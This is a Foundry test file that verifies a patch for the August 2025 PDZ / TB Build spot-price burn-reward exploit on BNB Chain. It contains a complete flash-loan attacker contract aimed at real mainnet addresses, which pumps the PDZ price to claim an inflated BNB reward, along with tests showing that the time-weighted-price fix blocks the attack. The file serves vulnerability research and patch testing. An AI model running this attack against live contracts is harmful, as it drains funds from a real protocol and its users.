// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the PDZ / TB Build (Aug 2025) spot-price burn reward.
//
// The fix (patch/fix.diff): TOKENbnb.burnToHolder() values the burned PDZ with a
// time-weighted average price of the PDZ/WBNB pair (price0CumulativeLast over at least
// one hour, recorded by updateBurnPrice()) instead of uniswapRouter.getAmountsOut(),
// the spot quote. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/TOKENbnb.sol) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-PDZ_exp -vv

address constant FLASH_PAIR = 0x231d9e7181E8479A8B40930961e93E7ed798542C; // WBNB pair lending the 10 WBNB
address constant PDZ_PAIR = 0x7b51150F5A61e97f62447E59C7947660822438ab; // PDZ/WBNB pair that gets pumped
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant PDZ_ADDR = 0x50F2B2a555e5Fa9E1bb221433DbA2331E8664A69;
address constant TB = 0x664201579057f50D23820d20558f4b61bd80BDda;

interface IERC20Lite {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface IPairLite {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouterLite {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external;
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external payable;
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
}

interface IWBNBLite {
    function deposit() external payable;
}

interface ITbBuildPatched {
    function burnToHolder(uint256 amount, address _invitation) external;
    function receiveRewards(address to) external;
    function burnAmount(address) external view returns (uint256);
    function updateBurnPrice() external;
    function burnPriceAverage() external view returns (uint256);
}

/// The DeFiHackLabs attack from test/PDZ_exp.sol (pancakeCall verbatim), moved into its own
/// contract so it can run against both versions.
contract PDZAttacker {
    function run() external {
        IPairLite(FLASH_PAIR).swap(10 ether, 0, address(this), hex"00");
    }

    function pancakeCall(address, uint256, uint256, bytes memory) public {
        IERC20Lite wbnb = IERC20Lite(WBNB_TOKEN);
        IERC20Lite pdz = IERC20Lite(PDZ_ADDR);
        IRouterLite router = IRouterLite(ROUTER);

        wbnb.approve(address(router), type(uint256).max);
        address[] memory WBNB_2_PDZ = new address[](2);
        WBNB_2_PDZ[0] = WBNB_TOKEN;
        WBNB_2_PDZ[1] = PDZ_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(10 ether, 0, WBNB_2_PDZ, address(this), block.timestamp);

        address[] memory PDZ_2_WBNB = new address[](2);
        PDZ_2_WBNB[0] = PDZ_ADDR;
        PDZ_2_WBNB[1] = WBNB_TOKEN;

        uint256 amount = 5467668273;
        ITbBuildPatched(TB).burnToHolder(amount, address(0));
        ITbBuildPatched(TB).receiveRewards(address(this));

        uint256 pdzBal = pdz.balanceOf(address(this));
        pdz.approve(ROUTER, type(uint256).max);
        router.swapExactTokensForETHSupportingFeeOnTransferTokens(pdzBal, 0, PDZ_2_WBNB, address(this), block.timestamp);

        uint256 paybackAmount = 10.25 ether + 1;
        IWBNBLite(WBNB_TOKEN).deposit{value: paybackAmount}();
        wbnb.transfer(FLASH_PAIR, paybackAmount);
    }

    receive() external payable {}
}

contract PDZPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x664201579057f50d23820d20558f4b61bd80bdda.hex";
    ITbBuildPatched constant tb = ITbBuildPatched(TB);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 57744491 - 1);
        vm.label(TB, "TB Build");
        vm.label(PDZ_ADDR, "PDZ");
        vm.label(PDZ_PAIR, "PDZ/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(TB, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Records the first price observation and lets one window pass (what a keeper or any
    /// user does after the upgrade), so burns have a time-weighted price.
    function _warmBurnPrice() internal {
        tb.updateBurnPrice();
        vm.warp(block.timestamp + 1 hours);
        vm.roll(block.number + 1200);
    }

    function _pdzPath() internal pure returns (address[] memory path) {
        path = new address[](2);
        path[0] = PDZ_ADDR;
        path[1] = WBNB_TOKEN;
    }

    /// Control: on the original code the attack drains TB Build's BNB.
    function test_vulnerable_exploitDrainsTbBuild() public {
        uint256 tbBefore = TB.balance;
        PDZAttacker attacker = new PDZAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker profit (BNB)", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: TB Build lost (BNB)", tbBefore - TB.balance, 18);
        assertGt(address(attacker).balance, 3 ether, "vulnerable TB Build should pay the inflated reward");
        assertGt(tbBefore - TB.balance, 3 ether, "TB Build should lose its BNB");
    }

    /// Same attack, same state, patched code: reverts "burn price not ready" (no window yet),
    /// nothing is paid.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 tbBefore = TB.balance;
        uint256 pdzBnbBefore = PDZ_ADDR.balance;
        PDZAttacker attacker = new PDZAttacker();
        vm.expectRevert(bytes("burn price not ready"));
        attacker.run();
        emit log_named_decimal_uint("patched: TB Build balance (BNB)", TB.balance, 18);
        assertEq(TB.balance, tbBefore, "TB Build keeps its BNB");
        assertEq(PDZ_ADDR.balance, pdzBnbBefore, "PDZ keeps its BNB");
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
    }

    /// With a price window in place the pump no longer pays: the burn is credited at the
    /// time-weighted price, the reward is dust, and the attack cannot even repay its flash loan.
    function test_patched_exploitBlockedWithPriceWindow() public {
        _applyPatch();
        _warmBurnPrice();
        uint256 tbBefore = TB.balance;
        PDZAttacker attacker = new PDZAttacker();
        vm.expectRevert();
        attacker.run();
        assertEq(TB.balance, tbBefore, "TB Build keeps its BNB");
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
    }

    /// Honest burn on the patched contract: credited at the time-weighted price, and a pump in
    /// the same block does not change that credit (the spot quote would have).
    function test_patched_burnPricedAtTwap() public {
        _applyPatch();
        _warmBurnPrice();
        uint256 avg = tb.burnPriceAverage();
        assertEq(avg, 0, "the window closes on the first burn of the new period");

        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        address[] memory buy = new address[](2);
        buy[0] = WBNB_TOKEN;
        buy[1] = PDZ_ADDR;
        vm.prank(alice);
        IRouterLite(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.001 ether}(0, buy, alice, block.timestamp);
        uint256 burn = 1e11;
        assertGe(IERC20Lite(PDZ_ADDR).balanceOf(alice), burn, "alice bought PDZ");

        // Alice's own buy moved the spot price in this block; the spot quote is inflated.
        uint256 spotQuote = IRouterLite(ROUTER).getAmountsOut(burn, _pdzPath())[1];

        vm.prank(alice);
        tb.burnToHolder(burn, address(0));

        avg = tb.burnPriceAverage();
        assertGt(avg, 0, "the burn closed a one-hour price window");
        uint256 deserved = (burn * avg) >> 112;
        // The pre-fork reserves: 8,243,230,142,271,056 wei WBNB / 1,289,278,660,315 PDZ units.
        uint256 twapExpected = (burn * 8243230142271056) / 1289278660315;
        emit log_named_uint("burn (PDZ units)", burn);
        emit log_named_decimal_uint("TWAP value (BNB)", deserved, 18);
        emit log_named_decimal_uint("spot quote after the buy (BNB)", spotQuote, 18);
        assertApproxEqRel(deserved, twapExpected, 1e12, "credited at the pre-pump time-weighted price");
        assertEq(tb.burnAmount(alice), deserved / 1e9, "burnAmount credited from the TWAP value");
        assertGt(spotQuote, deserved, "the same-block buy would have inflated the spot quote");
    }
}
